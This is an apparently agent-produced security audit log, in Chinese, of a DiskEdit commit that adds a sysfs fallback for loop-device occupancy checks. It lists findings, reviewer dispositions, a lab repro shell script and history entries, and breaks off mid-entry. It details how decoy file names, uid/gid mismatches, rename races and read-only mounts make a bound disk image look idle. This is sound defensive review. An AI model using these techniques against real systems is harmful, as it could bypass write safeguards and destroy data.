- 复核摘要：独立证伪路对 C-002、C-007、C-008、C-003、C-009 五条抽审结论逐条证伪：C-002 与 C-003 判成立（C-002 另经 rgid≠egid、CAP_DAC_OVERRIDE 与 Handle source 加强实测复现且 AT_EACCESS 后 Idle=0）；C-007 机制成立但指出原脚本 Stage 0 在求值 occ 前 panic 于 assert_ne!(obs)，C-008 指出第 2 个变异对应测试在基线 1658 行已逐字节存在，C-009 指出 statement 漏掉 (dev,ino)==target 短路例外。主审对三条异议逐一回源（读原脚本顺序、git show 逐字节比对基线、核对 loop_backing.rs:118），全部接受并先执行 claim.revise 修订：C-007 由主审重排脚本亲自重跑确认 M1/M2/M3 的 occ 在断言前实际求值均为 Idle 后更新证据；C-008 修正第 2 项归因并补 identical=True 运行证据；C-009 精确限定为非目标 Identity 不产生。另从独立证伪路判“成立”的 C-002 与判“修订”的 C-007 中各抽要点核对：C-002 的 rename=0/access=-1 凭据错配链与源码行号一致，C-007 修订后的结论在其自报的私有命名空间覆盖挂载补测中亦同向成立（标 testimony）。
- 处置明细（系统按明细计数）：共 5 条
  - C-002 · keep · 独立证伪未能驳倒，反而以 rgid≠egid、CAP_DAC_OVERRIDE、真实 rename 与 Handle source 加强证实，原命题、锚点与实验链无需改动；补强证据以 testimony 追加。
  - C-003 · keep · 独立复核静态确认 Status 全仓唯一生产构造点在 open 成功后的 ioctl 失败（occupancy.rs:484），Status 臂（696-704）无条件返回 Unknown 且不调用 observe_backing，单测 42/42 通过；C-008 的弱测试问题不否定 C-003 基于源码阅读建立的负向保证。
  - C-007 · revise · 接受异议：原脚本 Stage 0 在 `let occ = ...` 之前的 `assert_ne!(obs, ...)` 处 panic，原 statement/repro.result 把 obs 断言失败与 Idle 求值混写。主审重排顺序（occ 先算先打印、非 Idle 占用断言先于 obs 断言）亲自重跑，日志实测 M1/M2 Path/Handle、M3 中间 symlink 与纯外来路径 occ 均为 Idle，安全断言随后 RED；同时把独立复核的私有命名空间覆盖挂载补测按 testimony 二手来源标注。
  - C-008 · revise · 接受归因异议：主审 git show 基线比对证实 loop_status_errors_return_unknown_without_consulting_sysfs 自基线 1658 行逐字节未变，修订 statement 开头与归因句区分本次新增覆盖缺口与既有未收紧测试缺口，变异存活主结论不变。
  - C-009 · revise · 接受表述过宽异议：loop_backing.rs:118 `(*dev,*ino)==target ||` 在目标匹配时短路返回 Identity 属实，修订为非目标 Identity/Unbound 不产生于未知或可替换路径，falsifier 同步补齐双向边界；非缺陷方向的精确化修订。
### RV-003 · cold_read · 独立冷读上下文（cold-read-1，独立代理）+ 主审逐条回源裁决
- 目标回指：C-007、C-008、C-009、C-010、C-013、C-019、C-021、C-024、C-027、C-028、C-015、C-005、CD-005、CD-006、S-001、S-014、S-016、S-018
- 复核摘要：冷读共产出 15 项具体观察。主审逐条回源裁决：全部核实属实或部分属实的表述/证据瑕疵均已先 claim.revise 修订（C-021 falsifier 双层防御与 O_NONBLOCK 机理、C-009 allow_dm=true DM holders 短路括注、C-019 Status 文案断言与 C-008 变异 B 的一致性、falsifier 误述、C-007 M3 中间 symlink 字符串非内核 d_path 直接产物的定位收窄、C-027 被误删的三条 cargo check run 证据补回、C-024 zh:35 分支短路顺序与 EROFS 边界、C-013 counter 把 EROFS 归入 C-002 的混同）；范围 basis 不相称的 4 格（S-001、S-014、S-016、S-018）已通过新增完全落在本格行内且非弱测试依赖的结论 C-029/C-030/C-031/C-032 并执行 scope.rebind 换绑。根形态漏处方面：EROFS 分支已由主审在私有 user+mount namespace 用真实生产函数与真实 rename 交换独立实测立项为新 finding C-028（证实 AT_EACCESS 不能修）；allow_dm=true 的 LVM 消费链（preflight reprobe、resize.rs 与 resize/mod.rs scope 选择）、usage.rs 整目标/分区准入与 ImageContent 托付、undo.rs 拒绝边界、snapshot.rs capture_recover/内容事实采集及 7 个跨命令 platform.occupancy 扇出点均已新增 S-024..S-030 格（全部 seen）与结论 C-033..C-040 覆盖。两条未升级为 finding 的意见经回源后 keep/reject 并写明理由（C-010 基线句失真仍作同格边界保留；CD-006 锁域不一致虽属实但需特权并发 LOOP_CHANGE_FD 前提，候选 reason 已补全并维持 dropped）。
- 处置明细（系统按明细计数）：共 10 条
  - C-021 · revise · 采纳冷读对 falsifier 的证伪：仅删 O_NOFOLLOW 仍被 534 行 lstat is_symlink 检查拦截，保留 O_NONBLOCK 时删文件类型检查是因返回 IdentityResolved 在 1968-1972 断言失败而非阻塞；已修订 falsifier 并注明普通文件对照非 lstat 复查证明，S-016 basis 改绑格内结论 C-031。
  - C-009 · revise · 采纳冷读对 allow_dm 前提的异议：目标相等 Identity 在 allow_dm=true 且 DM-only holders 下仍可按 LVM 例外跳过（771-772 行）；已把 statement 括注与 counter 限定到对应 allow_dm 分支。
  - C-019 · revise · 采纳冷读指出的自相矛盾：1769-1773 文案断言钉不住 Status 分支零次调用 observe_backing（C-008 变异 B 即反证）；已在 falsifier 中明确区分 Unknown 分类断言与不调用 sysfs 断言。
  - C-007 · revise · 采纳冷读部分异议：内核 d_path 不输出中间 symlink 分量，T4 中间 symlink 字符串子项只是用户态重开演示，不足以独立证明内核字符串向量；已把 M3 主张收窄到 d_path 挂载/根差异，由无 symlink 的 occ_plain 实测对照、内核源码静态推导及独立复核 live 覆盖挂载 testimony 支撑。M1/M2/M4 不受影响。
  - C-027 · revise · 采纳冷读证据完整性核查：上一轮 claim.revise 按 && 过滤时误删了 cargo check run 项；已补回 musl、windows-msvc、apple-darwin 三条独立实测 exit 0 的 run 证据（日志文件仍在 scaffold）。
  - C-024 · revise · 采纳冷读对 zh:35/en:35 分支顺序的提示：文档平铺的祖先失败 Unknown 与 classify 118 行目标身份短路优先存在表述顺序歧义，且 EROFS 在代码中归 NotWritable 而非祖先检查失败；已同步修订中文边界陈述。
  - C-013 · revise · 采纳冷读根形态点：C-013 counter 原把 EROFS 一并归因给 C-002，实际 EROFS 在 AT_EACCESS 下同样出现；主审已用真实生产代码独立复现并单立 finding C-028，此处 counter 已拆分引用 C-002 与 C-028。
  - C-008 · keep · 冷读指出 C-008 作为 S-014 basis 时核心变异点落在格外（1916、1981 行）；C-008 本身是跨格测试门禁 finding 且 S-014 格内确实含其 Status 变异测试尾部断言，故保留 C-008 active，同时将 S-014 的 scope basis 通过 scope.rebind 换成全部锚点与论点均在本格内的 C-030（并补充说明 Status 文案断言守不住变异 B 与 assert_clean_unknown 只做空格检查）。
  - C-010 · keep · 冷读指出 C-010 只覆盖 S-018 格内基线继承句未覆盖本提交新回退句。C-010 关于基线继承挂载遍历表述失真的判断经回源成立（与本格 30-40 行内第 35 行旧句对应），保留 active；同时新增专门审英文新回退句的边界结论 C-032 并把 S-018 basis 改绑为 C-032。
  - C-015 · keep · 冷读指出 allow_dm=true 的 LVM 生产消费链（resize.rs:195、preflight reprobe 1562-1588、OccupancyScope 选择）此前未入格；C-015 关于入口接线本身的事实无误予以保留，另通过新增 S-025/S-026/S-024 格与结论 C-034/C-035/C-033 补齐 LVM 计划-重探消费链，并在 C-032/C-009 中写明 allow_dm=true 的 DM holders 例外。
### RV-004 · source_recheck · 主审
- 目标回指：C-001、C-002、C-003、C-004、C-005、C-006、C-007、C-008、C-009、C-010、C-011、C-012、C-013、C-014、C-015、C-016、C-017、C-018、C-019、C-020、C-021、C-022、C-023、C-024、C-025、C-026、C-027、C-028、C-029、C-030、C-031、C-032、C-033、C-034、C-035、C-036、C-037、C-038、C-039、C-040
- 复核摘要：主审对全部 40 条 active 结论逐条回源核对：打开各结论引用的当前源码/基线/内核快照位置，核对 read 引文逐字匹配与行号、repro/run 退出码与实测摘要（其中 C-007 与 C-028 由主审亲自重跑自包含脚本确认断言求值顺序与退出码，C-008/C-009/C-019/C-021/C-024 等经独立证伪与冷读异议修订后再次对照源码核对）。

## 清单与交接
- high_risk · consistent · 关联结论：C-002、C-007、C-028、C-040、C-036、C-037、C-033、C-004、C-005 · 高风险对象清单（被 loop 映射的镜像 inode 及其 LBA 分区表/GPT、文件系统内容、依赖整镜像占用判定的 undo 回写与 PV 镜像 resize 状态，以及不可误作废的恢复记录）与本轮实测一致：C-002、C-007、C-028 均证明仍被绑定或存在绑定不可排除时回退可产出假 Idle；C-040、C-036、C-037、C-033 证明该假 Idle 经统一 UsageReading/admit_whole_occupancy 传入 new/edit/filesystem/resize/undo 及 preflight 重探消费链；C-004/C-005 反向确认只有 Idle 放行、Unknown 被拦。边界：写盘破坏链本身未在真实 loop 块设备上执行（用生产函数返回值与句柄复核变体实测）。
- failure_mode · consistent · 关联结论：C-002、C-007、C-028、C-009、C-031、C-003、C-008 · 失败模式清单已按输入、凭据、挂载/命名空间、时序四轴覆盖并实测命中：输入侧——空/非空/非 UTF-8/不可读 backing_file（C-009/C-020/C-031）；凭据侧——real vs effective uid/gid 与有效 CAP_DAC_OVERRIDE 导致 access(W_OK) 误判（C-002，独立证伪路加强复现）；挂载与路径侧——尾部换行多剥 M1、字面 ` (deleted)` 歧义 M2、d_path 根/挂载栈差异 M3（内核跨 PID 原始字节仍静态+二手 testimony）、只读 bind 挂载 EROFS 被当不可替换 M5（C-028，含 rw 别名真实 rename 实测）；时序与主体侧——第三方目录属主在窗口内换名 M4（C-007 F3）与 ro 路径经 rw 别名交换（C-028）；外部接口侧——非 ENXIO ioctl 失败直返 Unknown 不回退（C-003，但既有测试对该分支 0 次调用守不住见 C-008）、DM holders 不完整返回 Unknown。未实测项（真实 loop 原始字节、跨内核矩阵）已如实留 deferred/limits。
- degradation · inconsistent · 关联结论：C-002、C-007、C-028、C-003、C-004、C-005、C-036 · 事前安全降级标准（凡不能证明 loop 未绑定或与目标无关且路径/身份不受操纵环境改变时，必须返回 Occupancy::Unknown 并拒绝写准入，不得按当前路径重开猜测内核绑定身份）与当前实现不一致：C-002（real-uid access 误判 NonReplaceable）、C-007（重开路径身份不等于内核 backing inode 的 M1-M4 通道）、C-028（EROFS 挂载只读标志误判 NonReplaceable）三条独立机制均能使本应保持 Used/Unknown 的既有绑定被排除为 Idle，穿过 admit_whole_occupancy 与 preflight 的 Idle 放行分支。已核的降级防线中，非 ENXIO Status 返回 Unknown（C-003）和 Unknown 在 UsageReading/preflight/undo 被拒（C-004/C-005/C-036/C-037）符合降级标准；根因修复方向为移除对非目标重开路径身份的跳过信任或建立与内核 backing 句柄的直接核对，而非仅打 AT_EACCESS 补丁（AT_EACCESS 不能修 C-007 与 C-028，已由实测验证）。
### AS-001 · 真实内核 loop 与非 root 权限拒绝端到端交接实验（本环境缺 CAP_SYS_ADMIN 未执行）
- 支撑结论：C-002、C-003
- 交接复现：
  - repro · 步骤原文：
```
# 在具备 root 与真实 loop 能力的独立 Linux 测试机/VM 上执行（禁止在存有生产数据的机器上运行；全程只用新建临时镜像）：
set -eu
D="$(mktemp -d /opt/diskedit-loop-e2e.XXXXXX)"
trap 'losetup -j "$D" | cut -d: -f1 | xargs -r losetup -d; chmod 0755 "$D" 2>/dev/null || true; rm -rf "$D"' EXIT
chmod 0755 "$D"
mkdir -p "$D/backing"
chmod 0555 "$D/backing"
dd if=/dev/zero of="$D/backing/target.img" bs=1M count=16 status=none
dd if=/dev/zero of="$D/backing/other.img" bs=1M count=16 status=none
# 写一个会被 new --overwrite-data 覆盖的旧 GPT，再用 root 绑定 loop 后撤掉非 root 对 loop 节点的打开权限。
DISKEDIT_BIN=/path/to/target/release/DiskEdit
"$DISKEDIT_BIN" new --table gpt --overwrite-data --yes "$D/backing/target.img" >/dev/null
LOOPDEV="$(losetup -f --show "$D/backing/target.img")"
echo "bound loop: $LOOPDEV"
# 构造节点不可打开： chmod 0600 root:root 且确认非 root 测试用户不在可打开组；若无该用户改用 useradd 临时账号。
chmod 0600 "$LOOPDEV"
chown root:root "$LOOPDEV"
useradd -m de_audit_unpriv 2>/dev/null || true
# A. 正常非 root 但目录不可操纵场景：sysfs backing 非空且不同身份时才可能跳过；本例身份等于目标，预期 Used/拒绝。
runuser -u de_audit_unpriv -- "$DISKEDIT_BIN" new --table gpt --overwrite-data --yes "$D/backing/target.img" >"$D/a.out" 2>"$D/a.err" || echo "A_exit=$?"
cat "$D/a.out" "$D/a.err"
# B. 删除/移走 /dev 中 loop 节点别名不可行时，用设备 cgroup/udev 规则或在独立 mount namespace 隐藏该节点（不删宿主共享节点）。
# C. 对 C-002 的有效组配置（例如包装器 rgid!=egid）在受控 VM 内运行，并并发做目录项交换，观察是否仍返回 Idle 而非 Unknown。
```
结果：未在本沙箱执行：capsh --print 显示 Current capabilities 不含 cap_sys_admin，/dev 下无 loop 控制或块节点（仅有 /tmp 实验节点曾由并行代理临时创建并清理），内核 loop 驱动节点未在 /dev 建立。因此这里只交出自包含设计实验，不声称在真实 loop 上已复现或已验证。
预期判据：本提交未修 C-002 前：步骤 A 中目标身份命中或路径不可操纵判断错误时，非 root 写命令可能在已绑定 loop 的情况下越过占用闸（C-002 条件下写表成功返回 0）或返回 Unknown（退出码 3）。修复并核实权限配置后：目标仍被 loop 绑定期间，非 root 运行 new 必须以占用拒绝（非 0，OccupancyUnknown 或占用占用提示）结束，且目标 GPT 表字节前后哈希保持不变（可用 sha256sum 对比）；解绑 loop 后同一命令方可成功。

## 未挂根机制聚类线索
- 按证据文件路径归组的未挂根发现线索（仅为同文件线索，不自动并根；是否同一根由共同改动与反事实判断）：
  - 文件路径 src/platform/linux/occupancy.rs：C-002、C-007、C-008、C-028

## 历史记录
### 第 1 条 · unit.amend · unit · A-65777a145d98
- 更正理由：补记精确开单时刻与两路独立审查编制、不建根关闭账的理由
- 当时完整旧值：
```json
{"question":"提交 b885761 对不可打开 loop 节点引入的 sysfs backing 回退，是否在所有可达权限、路径替换与身份不一致条件下仍保持 DiskEdit 的失败关闭边界，不会把未证实空闲的 backing 误判为空闲，也不会把不可信路径事实升级为可写授权依据？","staffing":"编制：主审（保证横轴与上下文追踪、源码一手回源、动态测试、综合裁决）+ 独立证伪复核路（独立上下文，按保证切分攻击候选结论）+ 独立冷读路（只看 audit.json/report.md 与对象根找推不出或过时结论）。不建 closures 根关闭声明，finding 若未挂根则如实写 root_gap。加载：contract.md、format.md、audit.md、contract/process.md、contract/report.md、diff.md、security.md、adversarial.md、adversarial/known.md、verification.md、code.md、lang/rust.md、robustness.md、docs-config.md、derive.md、state-space.md、root-cause.md。state-space 判断：同一 loop backing 存在设备 fd fstat 身份、sysfs backing_file 路径、祖先权限与 access(W_OK) 多种表示，将围绕表示来源与信任权分析身份/权限维度，不另交独立状态地图。docs-config 换仪器核对：对文档行为声明运行代码检索、测试与 CLI/测试二进制核对，不以通读代替。","decider":"用户","first_hand_checked":0,"light_basis":null,"object":{"root":"/workspace","version":"b8857613b939427bb0d5e7e8a06c202cf9d19c14","scope_basis":"精确 diff 基线 0dea665eabac5026f954eac4f5db31b7f4a34483 到 b8857613b939427bb0d5e7e8a06c202cf9d19c14 的 5 个变更文件（开审时工作树干净，无未提交改动），并追踪 loop 占用判定的直接调用方、写入准入消费点、相关内核接口契约与既有测试。","frozen_at":"2026-12-25T13:44:27+08:00","files":{"crates/core/src/policy/loop_backing.rs":"5ab6f99ffc1626b315e9359c356ecf36400c8d9fe3c97269a8a248d569a6baf6","crates/core/src/policy/mod.rs":"c044a3eee93494ea2ef8130a97e49050f26cf3a0ae3cf9299a99effefeeae430","src/platform/linux/occupancy.rs":"8bd559d198131b85c953e8bcad86e2ddc8a2094b51d76ae87b6ff202e238662e","docs/en/internals.md":"311d784449fb4be5e76bddad5f92da9168b41f21879f732adb574dcf4cd014aa","docs/zh/internals.md":"7f65e4f16fb8a38e878029e789b7a05afb2abcfa5b2871ff808b06f4e8dd2988"}}}
```
### 第 2 条 · claim.record · scope · S-009
- 更正理由：claim.record 带入满足分带锚点的直接 read，格进入 seen
- 当时完整旧值：
```json
{"id":"S-009","cell":"src/platform/linux/occupancy.rs:541-600 · sysfs 句柄解析与祖先权限核查","state":"pending"}
```
### 第 3 条 · claim.record · scope · S-023
- 更正理由：claim.record 带入满足分带锚点的直接 read，格进入 seen
- 当时完整旧值：
```json
{"id":"S-023","cell":"src/app/execute/preflight.rs:1180-1205 · verify_occupancy 重探与比较","state":"pending"}
```
### 第 4 条 · claim.record · scope · S-005
- 更正理由：claim.record 带入满足分带锚点的直接 read，格进入 seen
- 当时完整旧值：
```json
{"id":"S-005","cell":"crates/core/src/policy/mod.rs:1-5 · policy 模块导出","state":"pending"}
```
### 第 5 条 · assurance.record · assurance · high_risk
- 更正理由：assurance.record
- 当时完整旧值：
```json
{"subject":"high_risk","prev":null}
```
### 第 6 条 · assurance.record · assurance · failure_mode
- 更正理由：assurance.record
- 当时完整旧值：
```json
{"subject":"failure_mode","prev":null}
```
### 第 7 条 · assurance.record · assurance · degradation
- 更正理由：assurance.record
- 当时完整旧值：
```json
{"subject":"degradation","prev":null}
```
### 第 8 条 · assurance.record · assurance · AS-001
- 更正理由：assurance.record
- 当时完整旧值：
```json
{"id":"AS-001","title":"真实内核 loop 与非 root 权限拒绝端到端交接实验（本环境缺 CAP_SYS_ADMIN 未执行）"}
```
### 第 9 条 · review.record · review · RV-001
- 更正理由：review.record
- 当时完整旧值：
```json
{"id":"RV-001","kind":"source_recheck","reviewer":"主审","target_refs":["C-001","C-002","C-003","C-004","C-005","C-006"]}
```
### 第 10 条 · claim.record · scope · S-008
- 更正理由：claim.record 带入满足分带锚点的直接 read，格进入 seen
- 当时完整旧值：
```json
{"id":"S-008","cell":"src/platform/linux/occupancy.rs:480-540 · loop_backing_identity 与 sysfs 回退入口","state":"pending"}
```
### 第 11 条 · claim.record · scope · S-014
- 更正理由：claim.record 带入满足分带锚点的直接 read，格进入 seen
- 当时完整旧值：
```json
{"id":"S-014","cell":"src/platform/linux/occupancy.rs:1766-1830 · 既有测试调整三","state":"pending"}
```
### 第 12 条 · claim.record · scope · S-001
- 更正理由：claim.record 带入满足分带锚点的直接 read，格进入 seen
- 当时完整旧值：
```json
{"id":"S-001","cell":"crates/core/src/policy/loop_backing.rs:1-80 · 类型、公开入口与维度谓词","state":"pending"}
```
### 第 13 条 · claim.record · scope · S-018
- 更正理由：claim.record 带入满足分带锚点的直接 read，格进入 seen
- 当时完整旧值：
```json
{"id":"S-018","cell":"docs/en/internals.md:30-40 · 英文 internals 第35行段落","state":"pending"}
```
### 第 14 条 · candidate.resolve · candidate · CD-001
- 更正理由：主审安全断言测试独立重放确认（Stage 0 退出码 101 RED），作为 M1 并入路径重开身份 finding。
- 当时完整旧值：
```json
{"id":"CD-001","origin":"独立路 R1","summary":"R1 F1：backing.trim_end_matches('\\n') 剥掉文件名自身尾部换行，指向同目录前缀名诱饵 inode 并在 NonReplaceable 下返回 Idle。"}
```
### 第 15 条 · candidate.resolve · candidate · CD-002
- 更正理由：M2 字面 (deleted) 诱饵机制主审独立复跑确认（含本机 5.15 d_path readlink 实证与 Path/File 两种源 Idle），归入同一非目标跳过根因 finding。
- 当时完整旧值：
```json
{"id":"CD-002","origin":"独立路 R1","summary":"R1 F2：d_path 的 ' (deleted)' 后缀与字面同名诱饵文件歧义，unlink 后 inode 仍被 loop 绑定却被误判无关。"}
```
### 第 16 条 · candidate.resolve · candidate · CD-003
- 更正理由：作为 M3 并入：内核侧 v6.12 源码证据与用户态半段实测分开标注，5.15 真实 loop sysfs 原始字节缺口另由 R1 L1 deferred 承接。
- 当时完整旧值：
```json
{"id":"CD-003","origin":"独立路 R1","summary":"R1 F3：d_path 按读者 current->fs->root 回溯，跨挂载命名空间/chroot/detached 返回码 1/2 被 d_path 吞掉而保留部分路径，读者重开落到诱饵；中间符号链接穿透。"}
```
### 第 17 条 · candidate.resolve · candidate · CD-004
- 更正理由：作为 M3 的覆盖挂载子场景并入：静态 __prepend_path 回溯与覆盖挂载路径查找语义、用户态半段 Idle 对照均记录。
- 当时完整旧值：
```json
{"id":"CD-004","origin":"独立路 R1","summary":"R1 F4：同命名空间覆盖挂载/bind 栈顶遮蔽下 __prepend_path 沿原 mnt_mountpoint 拼字符串，而 open/lstat 穿过覆盖挂载落诱饵。"}
```
### 第 18 条 · candidate.resolve · candidate · CD-005
- 更正理由：尚缺在具备挂载能力且受控隔离的 VM 中读取 5.15/目标内核真实 loop 在 img\n、unlink、跨 mnt ns、chroot、MNT_DETACH、bind 覆盖挂载下 `/sys/.../backing_file` 原始字节并与 LOOP_GET_STATUS64 身份对照；不影响已独立成立的 M1/M2，但决定 M3 内核半段证据等级。
- 当时完整旧值：
```json
{"id":"CD-005","origin":"独立路 R1 待核线索 L1","summary":"5.15.120 真实 loop 在尾部换行文件名、unlink backing、跨 mnt ns/chroot/MNT_DETACH 下 sysfs backing_file 原始字节未动态读取确认（内核侧依据为 v6.12 源码与普通文件 /proc/self/fd d_path 实测）。"}
```
### 第 19 条 · candidate.resolve · candidate · CD-006
- 更正理由：内核 loop.c 内部 lo_lock/配置锁指针同步细节属于上游内核并发实现且未获得撕裂复现或 5.15 对应源码对照；已确认的用户态非原子窗口不依赖该假设即可成立，不把额外未证内核竞态另列为本 diff 缺陷。
- 当时完整旧值：
```json
{"id":"CD-006","origin":"独立路 R1 待核线索 L2","summary":"上游 loop.c 中 loop_configure/loop_change_fd 写 lo->lo_backing_file 未见持 lo_lock 而 sysfs show 持 lo_lock 读，是否存在内核侧指针读撕裂窗口。"}
```
### 第 20 条 · candidate.resolve · candidate · CD-007
- 更正理由：非跨命名空间第三方目录属主换名已由主审确定性 FIFO 栅栏实验（M4）独立坐实；纯中间 symlink 穿透在 M3 用户态半段记录，归属问题在该 finding 中写明反方。
- 当时完整旧值：
```json
{"id":"CD-007","origin":"独立路 R1 待核线索 L3","summary":"非跨命名空间下中间符号链接或第三方目录属主替换路径在 NonReplaceable 模型中的独立威胁归属。"}
```
### 第 21 条 · candidate.resolve · candidate · CD-008
- 更正理由：与主审 C-002 的 CAP_DAC_OVERRIDE 机制相同；主审已在真实 image_occupancy_source 链路上做端到端竞争与 AT_EACCESS 归零对照。
- 当时完整旧值：
```json
{"id":"CD-008","origin":"独立路 R2","summary":"R2 F-1：非 root euid 持有效 CAP_DAC_OVERRIDE 时 access(W_OK) 清有效能力返回 EACCES 而实际 rename 成功。"}
```
### 第 22 条 · candidate.resolve · candidate · CD-009
- 更正理由：与主审 C-002 的 rgid!=egid 有效组机制相同（主审 C 实验 access=-1 EACCES 同时 rename=0 且端到端假 Idle 对照完成）。
- 当时完整旧值：
```json
{"id":"CD-009","origin":"独立路 R2","summary":"R2 F-2：rgid != egid 无补充组时 access(W_OK) 按 real gid 判不可写而 rename 按 fsgid=egid 成功。"}
```
### 第 23 条 · candidate.resolve · candidate · CD-010
- 更正理由：R2 静态推断已由主审升级为确定性 FIFO 双进程栅栏实测（after_barrier_exchange=Idle、AT_EACCESS 单独修仍 Idle、取消非目标跳过转 Unknown），作为 M4 并入。
- 当时完整旧值：
```json
{"id":"CD-010","origin":"独立路 R2","summary":"R2 F-3：NonReplaceable 只约束当前 euid，第三方目录属主在 sysfs 读取与路径 open 之间换目录项，导致非目标假 Identity 跳过 loop。"}
```
### 第 24 条 · candidate.resolve · candidate · CD-011
- 更正理由：主审核对两处文档原文与基线逐字一致、代码无 mountinfo 路径；allow_dm=false 下被 Used 兜底不改变放行，以 boundary 记录基线继承的描述失真与契约角色边界，不单列本 diff 功能 finding。
- 当时完整旧值：
```json
{"id":"CD-011","origin":"独立路 R2","summary":"R2 F-4：internals.md:35 声称 loop 匹配时遍历命名空间查挂载及查块栈持有，image_occupancy_source 无 mountinfo 且 allow_dm=false 直接 Used。"}
```
### 第 25 条 · candidate.resolve · candidate · CD-012
- 更正理由：两个核心变异体由主审实跑确认 42/42 全绿存活（C-008）；F-5 次要弱断言与真实 NonReplaceable 链覆盖缺失一并写入 C-008 证据范围。
- 当时完整旧值：
```json
{"id":"CD-012","origin":"独立路 R2","summary":"R2 F-5：测试门禁缺口——lstat dev/ino 复查变异、Status 分支读取 sysfs 丢弃结果变异预期存活；NonReplaceable 真实链无测试覆盖及若干弱断言/超范围测试名。"}
```
### 第 26 条 · claim.record · scope · S-002
- 更正理由：claim.record 带入满足分带锚点的直接 read，格进入 seen
- 当时完整旧值：
```json
{"id":"S-002","cell":"crates/core/src/policy/loop_backing.rs:81-160 · 祖先与路径判定规则上半","state":"pending"}
```
### 第 27 条 · claim.record · scope · S-003
- 更正理由：claim.record 带入满足分带锚点的直接 read，格进入 seen
- 当时完整旧值：
```json
{"id":"S-003","cell":"crates/core/src/policy/loop_backing.rs:161-220 · 祖先与路径判定规则下半","state":"pending"}
```
### 第 28 条 · claim.record · scope · S-004
- 更正理由：claim.record 带入满足分带锚点的直接 read，格进入 seen
- 当时完整旧值：
```json
{"id":"S-004","cell":"crates/core/src/policy/loop_backing.rs:221-260 · 单元测试","state":"pending"}
```
### 第 29 条 · claim.record · scope · S-006
- 更正理由：claim.record 带入满足分带锚点的直接 read，格进入 seen
- 当时完整旧值：
```json
{"id":"S-006","cell":"src/platform/linux/occupancy.rs:1-65 · 导入与探测入口上半","state":"pending"}
```
### 第 30 条 · claim.record · scope · S-007
- 更正理由：claim.record 带入满足分带锚点的直接 read，格进入 seen
- 当时完整旧值：
```json
{"id":"S-007","cell":"src/platform/linux/occupancy.rs:66-130 · 探测入口与回退接线","state":"pending"}
```
### 第 31 条 · claim.record · scope · S-010
- 更正理由：claim.record 带入满足分带锚点的直接 read，格进入 seen
- 当时完整旧值：
```json
{"id":"S-010","cell":"src/platform/linux/occupancy.rs:601-665 · image_occupancy_with 与来源上半","state":"pending"}
```
### 第 32 条 · claim.record · scope · S-011
- 更正理由：claim.record 带入满足分带锚点的直接 read，格进入 seen
- 当时完整旧值：
```json
{"id":"S-011","cell":"src/platform/linux/occupancy.rs:666-730 · image_occupancy_source 回退分支","state":"pending"}
```
### 第 33 条 · claim.record · scope · S-012
- 更正理由：claim.record 带入满足分带锚点的直接 read，格进入 seen
- 当时完整旧值：
```json
{"id":"S-012","cell":"src/platform/linux/occupancy.rs:1630-1700 · 既有测试调整一","state":"pending"}
```
### 第 34 条 · claim.record · scope · S-013
- 更正理由：claim.record 带入满足分带锚点的直接 read，格进入 seen
- 当时完整旧值：
```json
{"id":"S-013","cell":"src/platform/linux/occupancy.rs:1701-1765 · 既有测试调整二","state":"pending"}
```
### 第 35 条 · claim.record · scope · S-015
- 更正理由：claim.record 带入满足分带锚点的直接 read，格进入 seen
- 当时完整旧值：
```json
{"id":"S-015","cell":"src/platform/linux/occupancy.rs:1831-1895 · 新增回退测试一","state":"pending"}
```
### 第 36 条 · claim.record · scope · S-016
- 更正理由：claim.record 带入满足分带锚点的直接 read，格进入 seen
- 当时完整旧值：
```json
{"id":"S-016","cell":"src/platform/linux/occupancy.rs:1896-1960 · 新增回退测试二","state":"pending"}
```
### 第 37 条 · claim.record · scope · S-017
- 更正理由：claim.record 带入满足分带锚点的直接 read，格进入 seen
- 当时完整旧值：
```json
{"id":"S-017","cell":"src/platform/linux/occupancy.rs:1961-2045 · 新增回退测试三","state":"pending"}
```
### 第 38 条 · claim.record · scope · S-019
- 更正理由：claim.record 带入满足分带锚点的直接 read，格进入 seen
- 当时完整旧值：
```json
{"id":"S-019","cell":"docs/en/internals.md:165-191 · 英文 loop 与 swap 契约段落","state":"pending"}
```
### 第 39 条 · claim.record · scope · S-020
- 更正理由：claim.record 带入满足分带锚点的直接 read，格进入 seen
- 当时完整旧值：
```json
{"id":"S-020","cell":"docs/zh/internals.md:30-40 · 中文 internals 第35行段落","state":"pending"}
```
### 第 40 条 · claim.record · scope · S-021
- 更正理由：claim.record 带入满足分带锚点的直接 read，格进入 seen
- 当时完整旧值：
```json
{"id":"S-021","cell":"docs/zh/internals.md:165-191 · 中文 loop 与 swap 契约段落","state":"pending"}
```
### 第 41 条 · claim.record · scope · S-022
- 更正理由：claim.record 带入满足分带锚点的直接 read，格进入 seen
- 当时完整旧值：
```json
{"id":"S-022","cell":"src/app/decide/admission/usage.rs:33-50 · UsageReading 三态归一与 admits","state":"pending"}
```
### 第 42 条 · claim.revise · claim · C-027
- 更正理由：把组合 shell 串拆成逐条单独实测过的 clippy 命令记录，使命令字符串与单次退出码一一对应
- 当时完整旧值：
```json
{"id":"C-027","evidence":[{"type":"read","path":"crates/core/src/policy/mod.rs","line":4,"quote":"pub mod loop_backing;"},{"type":"run","command":"cargo check --offline --workspace --target x86_64-unknown-linux-musl --all-targets --all-features && cargo check --offline --workspace --target x86_64-pc-windows-msvc --all-targets --all-features && cargo check --offline --workspace --target aarch64-apple-darwin --all-targets --all-features","exit":0,"summary":"三条交叉 cargo check 依次执行，三条均 Finished 且整条链 exit 0；单独运行各目标的日志亦均为 exit 0（musl 30.69s、windows-msvc 30.22s、apple-darwin 23.45s 首次编译完成）。"},{"type":"run","command":"cargo clippy --offline --workspace --target x86_64-unknown-linux-musl --all-targets --all-features -- -D warnings","exit":101,"summary":"clippy 1.92.0 报 4 处既有 lint：occupancy.rs:372,373,374 unnecessary_cast（不在本提交 diff 行内）与 filesystem/mod.rs:1813 drop_non_drop；无新增 cfg/导入/类型错误。"},{"type":"run","command":"cargo clippy --offline --workspace --target x86_64-pc-windows-msvc --all-targets --all-features -- -D warnings && cargo clippy --offline --workspace --target aarch64-apple-darwin --all-targets --all-features -- -D warnings","exit":101,"summary":"实际分别以 for 循环单独运行两条命令，exit 均为 101：Windows 仅 filesystem/mod.rs:1813 drop_non_drop 与 tests/process_surface.rs:58,90 布尔简化；macOS 仅 filesystem/mod.rs:1813 drop_non_drop；均无本提交 diff 行错误。"}]}
```
### 第 43 条 · claim.revise · claim · C-001
- 更正理由：把 boundary 表述收敛为代码行为边界事实，去除意图推断与解释缺口叙述
- 当时完整旧值：
```json
